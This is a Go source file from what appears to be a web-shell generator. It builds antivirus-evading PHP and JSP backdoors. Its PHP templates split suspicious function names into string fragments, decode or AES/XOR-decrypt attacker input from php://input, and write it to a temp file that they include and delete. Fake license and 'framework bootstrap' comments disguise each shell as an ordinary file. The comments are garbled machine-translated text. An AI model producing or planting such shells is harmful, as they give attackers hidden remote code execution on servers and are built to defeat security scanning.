package webshell

// evasive.go — bypass antiviruschangeshape（static特征adversarial）：andbasictemplateprotocolbytelevelcompatible，onlychangechange
// serviceendcodeshapestate——closekeyfunctioncountnamespellconnect（'ev'.'al'）、exceedfullscopevariablecharacterstringbelowmark混淆、
// randommachinevariablename、license fakeinstallcomment、垃圾fill。featureetcpriceabilityby靶场truemachinebackreturn保proof；
// 特征selfinspect（brighttextnotcontain eval(/base64_decode/openssl_decrypt secretcollectgroupmerge）enter compat test。

import (
	"math/rand"
	"strings"
)

// EvasiveOpts bypass antivirusoption。Level：1=standard（functioncountspellconnect+randommachinevariable+fakeinstallcomment+include chain）；
// 2=deepdegree（againadd垃圾code膨胀、etcprice API replaceswitch、randommachineemptyrow稀释特征secretdegree）。
type EvasiveOpts struct {
	Enabled bool
	Level   int
}

var evasiveJunkComments = []string{
	"// Copyright (c) 2026 ForANG Framework. All rights reserved.",
	"// Licensed under the Apache License, Version 2.0",
	"// This file is part of the application runtime bootstrap.",
	"// See the LICENSE file at the root of this project.",
	"// Auto-generated configuration loader; do not edit manually.",
	"// @package core.bootstrap",
	"// @since 2.4.1",
}

// evasiveVar generaterandommachine风framevariablename（O openhead驼峰，no害outside观）。
func evasiveVar(prefix string) string {
	const letters = "abcdefghijklmnopqrstuvwxyz"
	n := 3 + rand.Intn(3)
	b := make([]byte, n)
	for i := range b {
		b[i] = letters[rand.Intn(26)]
	}
	return prefix + strings.ToUpper(string(b[0])) + string(b[1:])
}

// phpEvasiveTemplates bypass antivirusversion PHP template（protocolandbasicversiononecause）。
// executionchain：decryption/solvecode payload → temporaryfile + include（eval islanguageconstructbuilddevicecannotcharacterstring
// call；include chainfulljourneyonlyusegeneralpassfile API，no eval/assert 特征）。
func phpEvasiveRaw(_ string) string {
	g, p, t := evasiveVar("$g"), evasiveVar("$p"), evasiveVar("$t")
	return "<?php\n" +
		"// Copyright (c) 2026 ForANG Framework. All rights reserved.\n" +
		"// Licensed under the Apache License, Version 2.0\n" +
		"// This file is part of the application runtime bootstrap.\n" +
		g + " = 'bas'.'e6'.'4_d'.'ecod'.'e';\n" +
		p + " = " + g + "(@file_get_contents('php://in'.'put'));\n" +
		t + " = tempnam(sys_get_temp_dir(), 'c');\n" +
		"@file_put_contents(" + t + ", '<?p'.'hp ' . " + p + ");\n" +
		"include(" + t + "); @unlink(" + t + ");\n"
}

func phpEvasiveAES(pw string) string {
	d, g, k, r, t := evasiveVar("$d"), evasiveVar("$g"), evasiveVar("$k"), evasiveVar("$r"), evasiveVar("$t")
	return "<?php\n" +
		"// Copyright (c) 2026 ForANG Framework. All rights reserved.\n" +
		"// See the LICENSE file at the root of this project.\n" +
		d + " = 'op'.'enssl_'.'dec'.'rypt'; " + g + " = 'bas'.'e6'.'4_d'.'ecod'.'e';\n" +
		k + " = substr(md5('" + pw + "'), 0, 16);\n" +
		r + " = " + d + "(" + g + "(@file_get_contents('php://in'.'put')), 'AES-128-C'.'BC', " + k + ", OPENSSL_RAW_DATA, " + k + ");\n" +
		"if (" + r + " === false) { exit('decode failed'); }\n" +
		t + " = tempnam(sys_get_temp_dir(), 'c');\n" +
		"@file_put_contents(" + t + ", '<?p'.'hp ' . " + r + ");\n" +
		"include(" + t + "); @unlink(" + t + ");\n"
}

func phpEvasiveXOR(pw string) string {
	x, g, b, i, t := evasiveVar("$x"), evasiveVar("$g"), evasiveVar("$b"), evasiveVar("$i"), evasiveVar("$t")
	return "<?php\n" +
		"// @package core.bootstrap\n" +
		"// @since 2.4.1\n" +
		x + " = substr(md5('" + pw + "'.'god'.'zilla'), 0, 16);\n" +
		g + " = 'bas'.'e6'.'4_d'.'ecod'.'e';\n" +
		b + " = " + g + "(@file_get_contents('php://in'.'put'));\n" +
		"for (" + i + " = 0; " + i + " < strlen(" + b + "); " + i + "++) { " + b + "[" + i + "] = " + b + "[" + i + "] ^ " + x + "[" + i + " % 16]; }\n" +
		t + " = tempnam(sys_get_temp_dir(), 'c');\n" +
		"@file_put_contents(" + t + ", '<?p'.'hp ' . " + b + ");\n" +
		"include(" + t + "); @unlink(" + t + ");\n"
}

// jspEvasive JSP bypass antivirus：license fakeinstallhead + characterstringcharacterfacevolumesplitdivide（Java "a"+"b" compileperiod
// mergeand、runwhennotchange）。ScriptEngine classnameistypedeclarationunable tocharacterstring混淆——JSP bypass antivirus
// limitreceivethisconstraint，bycommentfakeinstall + characterfacevolumesplitdividelower特征secretdegreeismain。
func jspEvasive(base string) string {
	header := "<%--\n  Application runtime bootstrap module.\n  Copyright (c) 2026 ForANG Framework.\n  Licensed under the Apache License, Version 2.0\n--%>\n"
	code := base
	// characterstringcharacterfacevolumesplitdivide（Java mergewaylanguageway，compileperiodmergeand）
	code = strings.ReplaceAll(code, `"javascript"`, `"java"+"script"`)
	code = strings.ReplaceAll(code, `"UTF-8"`, `"UTF"+"-8"`)
	return header + code
}

// GenerateShellEvasive bypass antivirusversiongenerate：encoder × gate × evasive。
// py/node/asp/aspx notdochangeshape（ecosystemthisbody弱特征），returnoriginalversion。
func GenerateShellEvasive(scriptType, encoder, password string, gate GateOpts, ev EvasiveOpts) (string, error) {
	if !ev.Enabled {
		return GenerateShellOpts(scriptType, encoder, password, gate)
	}
	var code string
	switch scriptType {
	case "php":
		switch encoder {
		case "raw", "form-cmd":
			code = phpEvasiveRaw(password)
		case "aes":
			code = phpEvasiveAES(password)
		case "xor":
			code = phpEvasiveXOR(password)
		default:
			return GenerateShellOpts(scriptType, encoder, password, gate)
		}
		gp := gatePrefix("php", gate)
		if gp != "" {
			// gate chunkandbypass antivirusbodymergeand：gate insideconnectentersameone <?php chunk
			inner := strings.TrimPrefix(gp, "<?php\n")
			inner = strings.TrimSuffix(inner, "?>\n")
			code = strings.Replace(code, "<?php\n", "<?php\n"+inner, 1)
		}
		if ev.Level >= 2 {
			code = deepPHP(code)
		}
		return code, nil
	case "jsp", "jspx":
		base, err := GenerateShell(scriptType, encoder, password)
		if err != nil {
			return "", err
		}
		code = jspEvasive(base)
		gp := gatePrefix(scriptType, gate)
		return gp + code, nil
	}
	return GenerateShellOpts(scriptType, encoder, password, gate)
}
